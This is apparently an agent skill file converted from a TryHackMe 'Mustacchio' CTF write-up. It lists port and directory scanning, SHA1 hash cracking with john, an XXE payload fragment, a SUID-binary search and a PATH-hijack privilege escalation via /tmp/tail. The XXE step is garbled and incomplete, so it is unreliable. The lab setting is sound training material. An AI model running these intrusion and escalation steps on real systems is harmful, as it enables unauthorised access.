---
id: challenge-mustacchio-240e1f
name: Mustacchio
description: Public write-up for Mustacchio.
category: web
triggers: [mustacchio, xxe, unknown]
tools: [nmap, gobuster, strings, file, john]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: slowdeb-tryhackme-a60c6759b7f1
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Mustacchio

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `slowdeb-tryhackme-a60c6759b7f1.json` (`TECH-5775BD3FDE8F3395`)
**Source validation:** `imported`

## When to use

- Mustacchio
- xxe
- Unknown

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
nmap -sV -sC -p- mustacchio.thm -oN nmap.txt

mustacchio.thm → you can add the ip of the room to /etc/hosts

-Pn → To bypass the blocking of ping probes

-sV → To determine service/version info

-p-  →  Scan all ports

-oN → Save scan to a file
```

### 2. Documented command 2

Run the documented command 2 and inspect its output.

```bash
gobuster dir --wordlist /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt --url http://mustacchio.thm/ -x .txt,.cgi,.php,.log,.bak,.xxx,.old

dir             → for directory brute-force

--wordlist   → Path of the wordlist

--url           →  Specify the url path

-x              → File extensions to search for
```

### 3. Documented command 3

Run the documented command 3 and inspect its output.

```bash
john user_hash --format=Raw-SHA1 --wordlist=/usr/share/wordlists/rockyou.txt
```

### 4. Documented command 4

Run the documented command 4 and inspect its output.

```bash
]>

  Joe Hamd
  
  &file;
```

### 5. Documented command 5

Run the documented command 5 and inspect its output.

```bash
find / -perm -4000 -type f -exec ls -la {} 2>/dev/null \;
find / -uid 0 -perm -4000 -type f 2>/dev/null
```

### 6. Documented command 6

Run the documented command 6 and inspect its output.

```bash
cd /tmp
echo '/bin/bash' > tail
chmod 777 tail
export PATH=/tmp:$PATH
```

## Placeholders to review

`SHA1`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
